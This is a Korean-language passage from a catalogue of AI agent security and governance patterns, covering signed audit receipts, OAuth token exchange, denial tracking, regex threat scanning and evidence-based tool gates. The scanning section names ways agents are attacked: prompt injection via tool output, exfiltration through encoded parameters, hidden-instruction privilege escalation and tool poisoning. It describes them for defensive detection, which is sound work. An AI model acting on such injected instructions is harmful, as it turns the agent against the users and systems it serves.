AI agent가 스스로 tool call을 실행하면, 일어난 일에 대한 변조 탐지 가능한 기록이 없다. 일반 로그는 나중에 고칠 수 있다. 규제 환경(금융, 의료, EU AI Act)에서는 agent가 언제 무엇을 했는지, policy 안에서 동작했는지 정확히 증명해야 한다. 일반 로그도 compliance 근거로 인정되지만(SOC 2, EU AI Act Article 12), 변조 탐지와 사후 부인 방지가 없고 암호 서명이 이를 더한다.

### Solution

실행 시점에 모든 agent 동작을 post-quantum 디지털 서명(ML-DSA)으로 서명한다. 각 tool call은 동작, 파라미터, 결과 hash, timestamp, policy 평가 결과를 담은 서명 영수증을 만든다. 영수증은 append-only 체인을 이루어 구조상 변조를 탐지할 수 있다. governance 레이어는 tool-calling 인터페이스를 감싸는 미들웨어로 동작한다. 1) 실행 전: 허용 tool, rate limit, 데이터 접근 규칙을 담은 policy 파일로 호출을 검사함 2) 실행: tool call을 정상 실행함 3) 실행 후: 영수증을 ML-DSA로 서명해 audit trail에 덧붙임.

### When to use

- 금융, 의료, EU AI Act 같은 규제 환경
- agent가 무엇을 했는지, policy를 지켰는지 증명해야 함
- agent 프레임워크가 tool-calling 미들웨어를 지원함

### Avoid when

- 호출마다 생기는 서명 지연을 받아들일 수 없음
- 서명 키를 관리하거나 활동량에 따라 늘어나는 영수증을 저장할 수 없음

### Trade-offs: Pros

- 변조 탐지 가능한 audit trail
- 실행 전 policy 강제
- quantum-safe 서명
- 프레임워크에 무관함

### Trade-offs: Cons

- tool call마다 서명 지연이 늘어남
- 키 관리가 필요함
- 영수증 저장량이 agent 활동에 비례해 선형으로 늘어남

### How to use it

- tool-calling middleware를 지원하는 모든 agent framework(LangChain, CrewAI, MCP 등)에 적용해요.
- 허용하는 tool, rate limit, 데이터 접근 규칙을 YAML policy로 정의해요.
- 서명한 receipt를 로컬에 저장하거나 compliance 시스템으로 내보내요.
- EU AI Act Article 12(기록 보관)와 SOC2 감사 증거로 사용해요.

### Evidence

- **근거 등급:** medium
- **가장 가치 있는 발견:**
  - SCITT 아키텍처(IETF RFC 9334)는 공급망 무결성을 위한 추가 전용(append-only) 서명 영수증 패턴을 검증해요
  - OWASP의 Agentic AI Threats and Mitigations 가이드(2025년 2월)는 로깅과 추적성을 에이전트 보안 위생의 일부로 다뤄요. 하지만 이 가이드와 OWASP Top 10 for Agentic Applications(ASI01-ASI10) 모두 감사 추적 부재를 이름 있는 상위 취약점으로 나열하지 않아요
- **검증되지 않음 / 불명확:** 대규모 환경에서 장기 저장과 검증 부담을 판단하려면 더 많은 운영 데이터가 필요해요

### References

- [asqav SDK](https://github.com/jagmarques/asqav-sdk) - 참조 구현이에요. 공개 사항: 이 SDK는 저자 본인의 상용 서명 서비스 [asqav.com](http://asqav.com/)의 클라이언트예요(Elastic License 2.0, Free/Pro/Enterprise 요금제). ML-DSA 서명은 그 서비스의 서버 쪽에서 실행되고, Ed25519/ES256은 로컬에서 서명한 영수증을 다뤄요. 그래서 "실행 시점에 서명"은 이 패턴의 설계 목표예요. 이 SDK의 클라우드 발급 영수증이 만들어지는 방식을 설명하는 말은 아니에요.
- [Tracekit](https://github.com/Cygnux-Labs/Tracekit) - 이 패턴의 오픈소스 구현이에요(기여자 소유, 공개함). 에이전트 밖의 서명 프로세스가 각 도구 호출을 실행 전에 정책과 대조해요(허용, 거부, 또는 사람 확인을 위해 보류). 그다음 호출, 결정, 결과를 Ed25519로 서명한 기록을 실행별 해시 체인에 추가해요. 이 체인은 오프라인에서 검증할 수 있어요. MIT 라이선스이고, 직접 호스팅하고 로컬에서 서명해요. 서명 프로세스가 에이전트의 OS 계정 밖에서 실행될 때만 체인이 변조에 저항해요.
- [IETF SCITT](https://datatracker.ietf.org/wg/scitt/about/) - 공급망 무결성(Supply Chain Integrity) 아키텍처예요.
- [OWASP Agentic AI Threats and Mitigations](https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/) - 에이전트 보안 위험을 다뤄요(OWASP Top 10 for Agentic Applications는 별도 문서예요).
- [ML-DSA (FIPS 204)](https://csrc.nist.gov/pubs/fips/204/final) - 양자 내성(post-quantum) 디지털 서명 표준이에요.
- 관련 패턴: [Policy-Gated Tool Proxy](https://policy-gated-tool-proxy.md/) - 같은 정책 검사 미들웨어와 변경 불가 감사 기록을 다뤄요. 이 패턴은 그 위에 암호학적 변조 증거와 부인 방지를 더해요. 프록시 패턴은 감사 로그에 서명하지 않아요.

---

## Delegated User Authorization (OAuth Token Exchange)

`delegated-user-auth-token-exchange` · [View Original →](https://agentic-patterns.com/patterns/delegated-user-auth-token-exchange/)

> 각 tool call 직전에 사용자 token과 agent 자신의 신원을 짧은 수명, 단일 audience, 최소 scope token으로 교환함. agent는 공유 super-credential 대신 위임되고 추적 가능한 권한으로 동작함.

### Diagrams & Code

```mermaid
sequenceDiagram
    participant U as User
    participant A as Agent orchestrator
    participant B as Token broker
    participant S as Authorization server
    participant R as CRM API
    U->>A: Request plus user token
    A->>B: Call needs contacts.read on the CRM API
    B->>S: Exchange subject_token and actor_token for resource plus scope
    S-->>B: Short-lived CRM token with sub and act
    B->>R: Call with the exchanged token
    R-->>B: Result
    B-->>A: Result
```

```javascript
POST /token HTTP/1.1
Host: auth.example.com
Content-Type: application/x-www-form-urlencoded
Authorization: Basic <agent-client-credentials>

grant_type=urn:ietf:params:oauth:grant-type:token-exchange
&subject_token=<user-access-token>
&subject_token_type=urn:ietf:params:oauth:token-type:access_token
&actor_token=<agent-own-credential>
&actor_token_type=urn:ietf:params:oauth:token-type:access_token
&resource=https://crm.example.com/api
&scope=contacts.read

# The issued access token, decoded, names both identities:
{
  "aud": "https://crm.example.com/api",
  "iss": "https://auth.example.com",
  "sub": "user-7f3a",
  "scope": "contacts.read",
  "act": { "sub": "agent-billing-assistant" }
}
```

### Problem

로그인한 사용자를 대신하는 enterprise agent에는 tool call 인증 방법이 흔히 두 가지 있고, 둘 다 결함이 있다. 공유 service account나 admin key를 쓰면 API가 요청자를 모르므로 사용자 권한을 적용할 수 없고, prompt injection이 agent의 전체 권한을 쓰게 된다(confused-deputy 문제). Token passthrough로 사용자 access token을 각 tool에 넘기면, MCP server 같은 제3자 tool server가 token을 읽고 다른 서비스에서 재사용할 수 있다. 결과적으로 한쪽은 권한 과다, 다른 쪽은 token 유출이 생기고, audit trail은 사람과 agent 쌍이 아닌 서비스만 기록한다.

### Solution

agent와 tool 사이에 LLM이 바꿀 수 없는 token broker(보통 orchestrator나 Policy-Gated Tool Proxy)를 둔다. 각 tool call 직전에 broker가 OAuth 2.0 Token Exchange(RFC 8693), 즉 on-behalf-of(OBO) 교환을 요청한다. 사용자 token을 subject_token으로, agent token을 actor_token으로 제시하고, resource나 audience로 대상 하나를 지정하며 그 호출에 필요한 scope만 요청한다. authorization server는 사용자를 sub, agent를 act로 담은 단일 audience의 짧은 수명 token을 돌려준다. 이는 impersonation이 아닌 delegation이며, API는 sub로 사용자 권한을, act로 실행 주체를 판단하고 두 번째 hop은 중첩 act claim으로 위임 체인을 만든다. durable 또는 background workflow에서는 재시도 가능한 각 step 안에서 교환하고 master token을 workflow state에 저장하지 않는다.

### When to use

- multi-tenant agent가 로그인한 사용자를 대신해 API를 호출함
- 사용자 token이 한 호출에 필요한 것보다 더 많은 서비스나 scope에 유효함
- audit 로그가 agent의 동작과 사용자의 직접 동작을 구분해야 함
- 대안이 공유 service account나 admin API key뿐임

### Avoid when

- tool에 사용자별 권한이 필요 없고 agent 자체 service 신원으로 충분함
- authorization server가 token exchange grant를 지원하지 않음
- 한 사용자가 자기 credential로 local agent를 실행함. 이때는 local credential broker를 사용함

### Trade-offs: Pros

- 각 호출이 API 하나에 필요한 최소 권한만 가짐
- 유출되거나 남용될 공유 super-credential이 없음
- 각 동작이 사람 subject와 agent actor 모두에 귀속됨
- 짧은 수명과 단일 audience가 유출 피해를 줄임

### Trade-offs: Cons

- 사용자, tool, scope별로 잠시 cache하지 않으면 tool call마다 authorization server 왕복이 하나 늘어남
- authorization server 지원과 audience, act를 검증하는 downstream API에 의존함
- authorization server가 요청 경로의 의존성이 됨
- tool이 바뀌면 policy와 scope 표를 유지 관리해야 함

### How to use it

1. **에이전트를 별도 OAuth client로 등록해요.** token endpoint에서 에이전트를 인증하고, 에이전트를 나타내는 token을 `actor_token`으로 보내요. RFC 8693은 client 인증이 없으면 유출된 token을 가진 누구나 그 token을 다른 token으로 교환할 수 있다고 경고해요.
2. **각 tool의 대상을 서버 쪽 registry에 고정해요.** 호출이 실제로 가는 URL을 `resource`로 보내요. 모델이 resource나 audience를 고르게 하지 마세요.
3. **audience 하나와 최소 scope만 요청해요.** RFC 8693은 요청한 권한을 모든 대상 서비스의 모든 scope의 곱으로 정의해요. 그래서 대상이 하나 늘 때마다 유출 시 닿을 수 있는 범위가 커져요.
4. **authorization server의 정책이 결정하게 해요.** 서버는 scope를 줄이거나, `invalid_target`으로 대상을 거부하거나, `act` claim 추가를 거절할 수 있어요. API가 기대하는 복합 token을 발급하도록 서버를 설정해요.
5. **두 identity 모두로 인가하고 로그를 남겨요.** API는 audience, scope, 만료를 검증해요. API는 `sub`에 사용자의 권한을 적용하고, 각 동작마다 `sub`와 `act`를 기록해요.
6. **오래 실행되는 run의 각 단계 안에서 교환해요.** 만료된 subject token은 다시 시도할 오류로 다루지 마세요. 별도의 "다시 동의 필요" 결과로 다뤄요.
7. **가능하면 token을 sender-constrained로 만들어요.** RFC 9700은 mutual TLS나 DPoP를 권장해요. 그러면 훔친 token만으로는 충분하지 않아요.

### Evidence

- **근거 등급:** `high` (IETF Standards Track 규격과 IETF Best Current Practice)
- **가장 가치 있는 발견:**
  - RFC 8693은 `urn:ietf:params:oauth:grant-type:token-exchange` grant를 정의해요. 이 규격은 resource server가 받은 토큰을 "backend service 호출에 넣기 알맞은 새 토큰"으로 바꾸는 방식을 설명해요. 새 토큰은 "downstream service에 맞게 범위를 더 좁힌" 토큰일 수 있어요. 이 규격은 delegation과 impersonation을 나누고, delegation 체인을 위한 `act` claim을 정의해요.
  - RFC 9700은 access token 권한을 "필요한 최소한으로 제한해야 한다(SHOULD)"고 말해요. 또 토큰은 "특정 resource server로 audience를 제한해야 한다(SHOULD)"고 말해요. resource server는 모든 요청에서 audience를 확인해야 해요.
  - RFC 9700은 가짜 resource server와 침해된 resource server를 토큰 유출 경로로 꼽아요. 대응책으로 sender-constrained 토큰과 audience 제한을 권장해요.
  - [OAuth.net 개요](https://oauth.net/2/token-exchange/)는 token exchange의 주요 용도로 "backend service가 downstream service를 호출할 때 원래 사용자를 대신해 동작하는 경우"를 꼽아요.
- **확인 안 됨 / 불분명:** RFC 8693은 신뢰 모델이나 토큰 문법에 요구사항을 두지 않아요. composite 토큰 발급은 authorization server 정책에 맡겨요. MCP 배포가 token exchange에 어떻게 연결되는지는 배포마다 달라요. 에이전트에서 일어난 confused-deputy 사고 수를 세는 공개 데이터는 없어요.

### References

- [RFC 8693: OAuth 2.0 Token Exchange](https://datatracker.ietf.org/doc/html/rfc8693): subject token, actor token, 권한 축소(downscoping), audience 제한을 다뤄요.
- [RFC 9700: OAuth 2.0 Security Best Current Practice](https://datatracker.ietf.org/doc/html/rfc9700): 권한 제한, audience 제한, 토큰 재사용(replay) 공격 대응책을 다뤄요.
- [OAuth.net: Token Exchange](https://oauth.net/2/token-exchange/): RFC 8693과 그 사용 방법을 개요로 설명해요.
- [Model Context Protocol](https://modelcontextprotocol.io/): AI 애플리케이션을 외부 시스템에 연결하는 오픈 소스 표준이에요. 전달한 토큰이 새어 나갈 수 있는 도구 영역이에요.
- 관련 패턴: [Local-First Credential Broker](https://local-first-credential-broker.md/) (한 사용자의 에이전트 프로세스 밖에 원본 자격 증명을 둬요), [Policy-Gated Tool Proxy](https://policy-gated-tool-proxy.md/) (토큰 교환이 일어나는 가로채기 지점이에요), [Exact-Action Authorization Binding](https://exact-action-authorization-binding.md/) (승인을 실제로 실행하는 동작에 묶어요), [Sandboxed Tool Authorization](https://sandboxed-tool-authorization.md/) (에이전트가 호출할 수 있는 도구를 제한해요)

---

## Denial Tracking & Permission Escalation

`denial-tracking-permission-escalation` · [View Original →](https://agentic-patterns.com/patterns/denial-tracking-permission-escalation/)

> 반복되는 tool 거부를 추적해 포괄 권한 요청이나 fallback 전략으로 자동 escalation함. 비대화형 환경에서 낭비되는 반복을 막음.

### Diagrams & Code

```javascript
class DenialTracker:
    counts: Map<string, number>   // tool_name -> denial count
    threshold: number = 3

    on_denial(tool_name):
        counts[tool_name] = (counts[tool_name] || 0) + 1
        if counts[tool_name] >= threshold:
            return ESCALATE
        return RETRY_DIFFERENT

    on_allow(tool_name):
        counts.delete(tool_name)   // reset on success
```

```mermaid
graph TD
    A[Tool Denied] --> B[Increment Counter]
    B --> C{Counter >= Threshold?}
    C -- No --> D[Retry with Different Approach]
    C -- Yes --> E{Interactive?}
    E -- Yes --> F[Prompt: Allow all for session?]
    E -- No --> G[Switch to Fallback Strategy]
    F -- Granted --> H[Add to alwaysAllow & Reset]
    F -- Denied --> G
    H --> I[Continue Execution]
    G --> J[Skip / Use Alternative / Abort]
```

### Problem

agent가 background job, CI/CD pipeline, headless 모드 같은 비대화형 환경에서 실행되면 권한 요청은 보통 자동 거부된다. agent가 같은 차단 tool을 계속 시도하면 절대 성공하지 않을 동작에 반복 예산을 낭비한다. 이는 조용한 실패, 멈춘 작업, 진전 없는 compute 소모로 이어진다. 대화형 모드에서도 사용자가 특정 tool을 반복 거부하면 agent가 인자만 조금 바꿔 다시 시도하는 같은 루프가 생긴다.

### Solution

현재 대화 범위의 tool별 거부 counter를 유지한다. 설정 가능한 임계값(보통 3) 이상 거부되면 재시도 대신 escalation한다. 대화형 모드에서는 사용자에게 포괄 권한을 요청한다(예: "Bash has been denied 3 times. Allow all Bash for this session?"). 비대화형 모드에서는 다른 tool 사용, 단계 건너뛰기, 명확한 오류로 중단 같은 fallback 전략으로 전환한다. 사용자가 포괄 권한을 주면 해당 tool을 세션 동안 harness의 persistent-allow 목록(Cline, Roo Code의 alwaysAllowRules, Claude Code의 permission rules 등)에 추가하고 counter를 초기화한다.

### When to use

- agent가 비대화형 또는 background 모드로 실행됨
- 권한 요청이 기본적으로 자동 거부됨
- agent가 진전 없이 차단된 tool을 재시도함

### Avoid when

- 모든 tool이 미리 승인됨
- agent가 주의 깊은 사용자와 대화형 모드로만 실행됨

### Trade-offs: Pros

- 낭비되는 반복 루프를 막음
- 실제 차단 요인을 일찍 드러냄
- 대화형 모드의 승인 피로를 줄임
- 구현이 매우 쉬움(counter 하나와 분기 하나)

### Trade-offs: Cons

- escalation 뒤 세션 포괄 권한이 공격 표면을 넓힘
- 임계값 조정에 실험이 필요함
- fallback 전략을 tool별로 정의해야 해 설정 부담이 늘어남

### How to use it

- **대화별 추적:** 거부 카운터는 세션 시작 때 초기화돼요. 대화 사이에 상태가 남지 않아요.
- **Subagent 격리:** Subagent는 자체 로컬 거부 추적을 유지해요. Subagent의 상태 쓰기가 부모에서는 no-op일 수 있기 때문이에요.
- **설정 가능한 임계값:** 도구마다 다른 임계값이 맞을 수 있어요. Shell 접근은 거부 2번 뒤에 escalation하고, 파일 읽기는 5번 뒤에 escalation할 수 있어요.
- **권한 단계와 결합:** 다층 권한 시스템과 함께 써요. 그러면 escalation이 최소한으로 필요한 범위만 허용해요 (예: Bash를 허용하되 읽기 전용 명령만 허용).

**적용할 때:**

- 프롬프트가 자동으로 거부되는 백그라운드 또는 headless agent 실행기
- 작업을 끝내려면 특정 도구가 필요한 CI/CD agent
- 승인 피로가 생기기 쉬운 장시간 대화형 세션

**Harness 상황 (October 2026 기준):**

주요 harness는 재료는 제공하지만 루프는 제공하지 않아요. Claude Code는 권한 모드(무인 실행 중 승인이 필요한 모든 것을 거부하는 `dontAsk` 포함)와 영구 권한 규칙을 제공해요. 하지만 반복 거부에 따른 자동 escalation은 없어요. 문서도 권한 설정만 설명해요. Cline과 Roo Code는 자동 승인 단계와 `alwaysAllowRules`를 제공해요. 조사한 framework 중 거부 횟수 escalation을 기본으로 제공하는 것은 없어요. 그래서 tool-permission hook이나 middleware에 카운터를 직접 구현해야 해요.

### References

- [AI Agent Patterns Playbook — Pattern 70: Denial Tracking](https://github.com/muriloscigliano/ai-playbook) — 이 기법을 제안한 playbook이에요(78개 중 Pattern 70). 다른 사용 사례가 알려지지 않은 개인 저장소예요. 그래서 현장에서 검증된 방법이 아니라 한 저자의 제안으로 보세요.
- [Claude Code permissions documentation](https://code.claude.com/docs/en/permission-modes) — 권한 모드와 영구 규칙을 설명해요. 무인 실행용 `dontAsk`도 포함해요. 거부 횟수에 따른 에스컬레이션은 없어요.
- 관련: [Human-in-the-Loop Approval Framework](https://app.notion.com/patterns/human-in-loop-approval-framework) — 첫 승인 게이트를 위한 보완 패턴이에요.
- 관련: [Hook-Based Safety Guard Rails](https://app.notion.com/patterns/hook-based-safety-guard-rails) — 거부 정책을 강제할 수 있는 외부 인터셉터예요.
- 관련: [Sandboxed Tool Authorization](https://app.notion.com/patterns/sandboxed-tool-authorization) — 에스컬레이션이 줄 수 있는 범위를 제한하는 범위 지정 권한이에요.

---

## Deterministic Threat Rule Scanning

`deterministic-threat-rule-scanning` · [View Original →](https://agentic-patterns.com/patterns/deterministic-threat-rule-scanning/)

> AI agent의 tool call과 skill 정의에서 알려진 위협 패턴을 탐지하기 위해 결정적 regex 규칙을 1차 보안 계층으로 적용함.

### Diagrams & Code

```javascript
function scan(content, rules):
    findings = []
    for rule in rules:
        for pattern in rule.patterns:
            matches = regex_match(pattern, content)
            if matches:
                findings.append({
                    rule_id: rule.id,
                    severity: rule.severity,
                    match: matches[0],
                    action: rule.action
                })
    return findings

// Integration point: intercept before agent processes tool output
function on_tool_response(tool_name, response):
    findings = scan(response, threat_rules)
    critical = findings.filter(f => f.severity == "CRITICAL")
    if critical:
        block_and_alert(tool_name, critical)
    return response
```

```mermaid
graph TD
    A[External Tool / MCP Server] --> B[Tool Response]
    B --> C[Threat Rule Scanner]
    C --> D{Matches Found?}
    D -->|CRITICAL| E[Block + Alert]
    D -->|HIGH/MEDIUM| F[Warn + Log]
    D -->|None| G[Pass to Agent]
    H[Skill Definition File] --> C
    I[Tool Description] --> C
```

### Problem

외부 tool(MCP server, function call, skill 파일)을 호출하는 AI agent는 tool 설명, 응답, skill 정의에 악성 내용이 숨어 있는 공격에 노출됨. 이런 공격에는 tool 출력을 통한 prompt injection, 인코딩된 파라미터를 통한 데이터 유출, 숨은 지시를 통한 권한 상승, 조작된 설명을 통한 tool poisoning이 있음. LLM 기반 탐지만으로는 이 위협을 믿을 수 없음. 공격자는 LLM을 유용하게 만드는 추론의 유연성을 악용하는 payload를 만들 수 있기 때문임. 보안에는 교묘한 prompt engineering으로 우회할 수 없는 결정적 기준선이 필요함.

### Solution

실제 agent 공격에서 관찰한 특정 위협 패턴을 각각 겨냥하는 결정적 regex 규칙 라이브러리를 유지함. 이 규칙은 agent가 처리하기 전에 tool 설명, tool call 인자, tool 응답, skill 정의 파일에 대해 실행됨. 각 규칙은 위협 범주(예: prompt injection, 데이터 유출, 권한 상승), 알려진 공격 서명에 맞는 regex 패턴 하나 이상, 심각도와 권장 조치(block, warn, log), true positive와 false positive 테스트 케이스를 지정함. 스캔 계층은 agent와 tool 사이에 위치하며, 정해진 가로채기 지점에서 내용을 검사함. CRITICAL 일치는 차단하고 알림을 보내며, HIGH/MEDIUM은 경고와 로그를 남기고, 일치가 없으면 agent에 전달함.

### When to use

- agent가 외부 MCP server의 tool 설명, 응답, skill 파일을 사용함
- prompt injection으로 우회할 수 없는 탐지 계층이 필요함
- LLM 보안 검토를 모호한 경우에만 쓰고 싶음

### Avoid when

- 규칙 업데이트 없이 새로운 공격을 탐지해야 함
- 위협 변화에 맞춰 규칙 라이브러리를 유지할 사람이 없음

### Trade-offs: Pros

- 결정적이고 감사 가능함: 모든 탐지 결정을 특정 규칙까지 추적 가능
- LLM 기반 보안 검토에 비해 지연이 거의 0
- prompt injection으로 우회 불가(규칙이 LLM context 밖에서 실행됨)
- 규칙을 조합할 수 있고 독립적으로 테스트 가능
- 계층형 방어의 일부로 LLM 기반 탐지를 보완함

### Trade-offs: Cons

- regex 규칙은 알려진 패턴만 잡음. 새로운 공격에는 규칙 업데이트가 필요함
- 재현율이 규칙 라이브러리의 범위에 본질적으로 제한됨
- 공격 패턴과 닮은 정상 내용에서 false positive가 날 수 있음
- 위협 환경 변화에 맞춘 지속적 유지보수가 필요함
- 패턴 매칭은 의미상 의도를 이해하지 못함(예: 정상 base64 문자열과 유출 payload 구분 불가)

### How to use it

1. **가로챌 지점을 고르세요.** 에이전트 프레임워크에 맞춰 고르세요:
  - Tool 설명 (tool을 등록할 때 스캔해요)
  - Tool 호출 인자 (실행 전에 스캔해요)
  - Tool 응답 (에이전트가 출력을 처리하기 전에 스캔해요)
  - Skill/plugin 정의 파일 (설치할 때 스캔해요)
2. **신뢰도가 높은 규칙부터 시작하세요.** 문서로 잘 알려진 공격 패턴을 대상으로 해요:
  - Tool 응답 안의 Base64로 인코딩한 payload
  - Unicode나 공백 기법으로 숨긴 지시문
  - Tool 사이에서 데이터를 빼내는 패턴
  - `sudo`, `chmod`, 또는 역할 조작을 통한 권한 상승
3. **에이전트 파이프라인에 동기 검사로 넣으세요:**
  - CRITICAL 결과(알려진 위험 패턴)는 차단해요
  - HIGH 결과(의심스럽지만 정상일 수도 있음)는 경고해요
  - 사고 후 분석을 위해 모든 것을 로그로 남겨요
4. **새 공격 기법이 나오면 규칙을 계속 고치세요.** 각 규칙에는 테스트 케이스를 넣으세요. 그래야 오탐이 다시 생겨 정밀도가 떨어지는 것을 막아요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - 이런 형태의 오픈소스 규칙 라이브러리가 있고, 관리되고 있어요(작성 시점에 9개 공격 범주에 걸쳐 29개 YAML 규칙). 그래서 이 방식은 실제로 구현하고 테스트할 수 있어요.
  - LLM 기반 검토 전에 결정적 스캔을 한 층 두면 비용과 지연 시간이 줄어요. regex는 규칙마다 마이크로초 단위로 실행돼요. 비싼 LLM 호출은 애매한 경우에만 써요.
- **검증되지 않음 / 불분명:**
  - 이 규칙 세트의 recall이나 precision을 평가한 공개 벤치마크는 없어요. 이 파일의 이전 버전은 PINT 벤치마크 수치를 인용했어요. 그 수치는 공개된 출처로 추적되지 않아서 삭제했어요.
  - 아직 규칙에 담기지 않은 새로운 공격 패턴에 대한 recall은 알 수 없어요.
  - 적대적 회피 기법(예: 인코딩 변형, Unicode 난독화)에 대한 효과는 체계적으로 벤치마크하지 않았어요.

### References

- [Agent Threat Rules (ATR)](https://github.com/panguard-ai/agent-threat-rules): 오픈 소스 규칙 라이브러리예요. 9개 범주에 걸쳐 29개의 결정적(deterministic) 탐지 규칙이 있어요. 범주에는 prompt injection, tool poisoning, data exfiltration, privilege escalation이 있어요. 작은 프로젝트(0 stars, 9 commits)이고, README는 이 프로젝트를 RFC/experimental 상태로 표시해요.
- [OWASP Top 10 for Large Language Model Applications](https://owasp.org/www-project-top-10-for-large-language-model-applications/): LLM 애플리케이션의 보안 위험을 분류하는 업계 프레임워크예요.
- 관련 패턴: [Deterministic Security Scanning Build Loop](https://deterministic-security-scanning-build-loop.md/): 같은 결정적 통제 아이디어를 다른 대상에 적용해요. 에이전트로 향하는 도구 트래픽을 스캔하지 않고, 에이전트가 빌드 루프에서 만드는 코드를 스캔해요.

---

## Evidence Questions, Not Verdict Questions

`evidence-questions-not-verdict-questions` · [View Original →](https://agentic-patterns.com/patterns/evidence-questions-not-verdict-questions/)

> 모델에게 allow/ask/block을 묻지 않음. 좁고 타입이 정해진 관찰형 질문을 묻고 코드가 답을 verdict로 줄이게 함. 하나로 합친 질문이 신뢰도가 낮은 질문이기 때문.

### Diagrams & Code

```javascript
// Evidence: use trusted probes for directly observable facts; models may abstain
blast_radius  = ask_enum("What does this command destroy?", BLAST_LEVELS)
reversible    = ask_enum("Can the effect be undone without a backup?", YES_NO)

// Verdict: computed in code, no model involved
if invalid_or_missing(blast_radius, reversible) -> ask
if below_calibrated_threshold(blast_radius, reversible) -> ask
if blast_radius in {user_data, system}     -> block
if blast_radius == project_source and !reversible -> ask
if blast_radius in {none, regenerable_artifacts} -> allow
otherwise                                  -> ask
```

### Problem

agent의 도구 앞 gate는 제안된 작업을 결정으로 바꿔야 함. 기본 구현은 모델에게 정책과 작업을 주고 allow, ask, block 중 하나를 물음. 답은 대체로 그럴듯하지만 판단이 얼마나 아슬아슬했는지 알려 주는 신호가 없음. 또 이 합친 질문은 '재생성 가능한 빌드 결과물 삭제는 괜찮고 사용자 데이터 삭제는 안 됨' 같은 정책의 구조를 버리고, 모델이 한 번의 token 분포 안에서 다시 추론하고 결정하게 만듦.

### Solution

하나의 verdict 질문을 두 종류의 일로 나누고 각각 잘하는 쪽에 맡김. 모델에게는 blast_radius, reversible, target_is_tracked_by_vcs처럼 작은 닫힌 답 집합을 가진 좁은 관찰형 질문만 묻고, 모델은 allow, ask, block이라는 단어를 보지 않음. 코드의 first-match 규칙 목록이 evidence를 verdict로 줄이며, 이 reducer는 결정적이고 diff, 단위 테스트, 리뷰가 가능함. 파일 시스템과 VCS 사실은 명령 문자열이 아닌 신뢰할 수 있는 probe로 얻고, 잘못되었거나 없거나 신뢰도가 부족한 evidence는 ask로 올림. 확인한 사실은 실제 실행하는 작업에 묶음. 질문에 allow / deny / block / approve 같은 verdict 어휘가 있으면 빌드를 실패시키는 lint 규칙으로 패턴을 강제함.

### When to use

- gate가 모델에게 제안된 작업을 allow / ask / block으로 분류하게 함
- 작성된 정책이 산문([CLAUDE.md](http://claude.md/), [AGENTS.md](http://agents.md/), runbook)으로 있고 모델이 결정 시점에 읽음
- gate의 실수가 크게 잘못 읽은 경우보다 아슬아슬한 오판임

### Avoid when

- 결정에 관찰 가능한 특징으로 나눌 수 없는 열린 판단이 정말로 필요함
- gate가 이미 모델 없는 순수 코드 조건식임

### Trade-offs: Pros

- reducer가 결정적이고 diff와 단위 테스트가 가능함. 같은 evidence는 항상 같은 verdict를 냄
- 신뢰도가 feature별로 나뉘어 조치 가능함. 낮은 신뢰도의 blast_radius는 무엇을 올릴지 정확히 알려 줌
- 정책 리뷰가 prompt engineering 지식 없이 읽을 수 있는 작은 코드 파일로 옮겨감
- evidence 질문이 싸고 좁아서 작은 모델이나 local 모델도 처리할 수 있음

### Trade-offs: Cons

- 호출이 더 많거나 더 구조화된 단일 호출이 필요하고, 프롬프트 하나보다 구성 요소가 많음
- feature 집합이 설계상 약속이 됨. 아무도 나열하지 않은 결과에는 질문이 없어 gate가 침묵함
- 누군가 측정을 해야 함. 측정 없이 threshold를 손으로 고르면 원래 문제가 재현되며, 측정한 corpus에서는 10번 중 6번 틀림
- 분해가 지나칠 수 있음. 질문 12개와 큰 reducer는 질문 3개와 표 하나보다 리뷰하기 나쁨

### How to use it

1. **verdict 질문을 찾아요.** 모델에게 사실 대신 행동을 묻는 곳을 프롬프트에서 찾아요. 보통 그곳은 프롬프트 하나이고, 보통 그것이 gate예요.
2. **글로 쓴 규칙이 이미 기대는 특징에 이름을 붙여요.** 글로 쓴 규칙을 가져와서 명사와 형용사에 밑줄을 그어요: *regenerable*, *user data*, *reversible*, *tracked*. 그것이 질문이 돼요. 규칙에 관찰할 수 있는 명사가 없으면, 이 패턴은 맞지 않아요. 그때 문제는 분해 문제가 아니고 판단 문제예요.
3. **질문마다 타입을 좁게 정해요.** 자유 텍스트보다, 그리고 0–1 점수보다 3–5개 값의 enum을 써요. enum이 있어야 reducer가 threshold 대신 표가 돼요.
4. **reducer를 코드 안에서 first-match 규칙으로 써요.** 잘못된 evidence, 빠진 evidence, 모호한 evidence, 확신이 낮은 evidence는 어떤 allow 규칙보다 먼저 명시적인 escalation 경로에 둬요. 순서가 중요해요. 순서는 명시적이어야 해요.
이 파일이 리뷰어 앞에 놓는 결과물이에요.
5. **호출을 기록하고, 특징마다 측정해요.** 오프라인에서 다시 돌릴 수 있는 fixture 모음을 유지해요. 그러면 테스트가 threshold를 확인해요. 그리고 모델을 업그레이드하면, 아무도 모르는 동작 변화 대신 diff로 보여요.
6. **회귀를 lint로 잡아요.** evidence 질문에 verdict 어휘가 들어가면 빌드를 실패시켜요. 어떤 verdict 경로에 맞는 규칙이 없어도 빌드를 실패시켜요.

이 패턴은 enforcement 층을 대신하지 않고 보완해요. 이 패턴은 gate가 무엇을 믿을지 정해요. [policy-gated-tool-proxy](https://policy-gated-tool-proxy.md/)는 gate가 어디에 있을지 정해요. [consequence-family-coverage-audit](https://consequence-family-coverage-audit.md/)는 reducer의 규칙이 도구가 실제로 일으킬 수 있는 결과 종류를 다 다루는지 확인해요.

### Evidence

- **근거 등급:** `low` — 공개된 계측 코퍼스 하나, 관리자 한 명, 독립적인 재현 없음.
- **가장 가치 있는 발견:**
  - `rm -rf node_modules`에 대한 기록된 호출 하나에서, 하나로 합친 allow/ask/block 질문은 allow 0.42 / block 0.35 / ask 0.23을 반환했어요. 1위와의 차이는 0.07이에요. 이 값은 같은 호출을 반복할 때 보인 ±0.01 변동의 약 7배예요. 따라서 순서는 실제이지만, 모델은 판정 레이블 사이에서 선호가 약해요. 이 확률은 정확성을 측정하지 않아요. 같은 호출에서 같은 모델에 좁은 `blast_radius` 질문을 했을 때, 모델은 "다시 생성할 수 있는 산출물만"이라고 0.97로 답했어요.
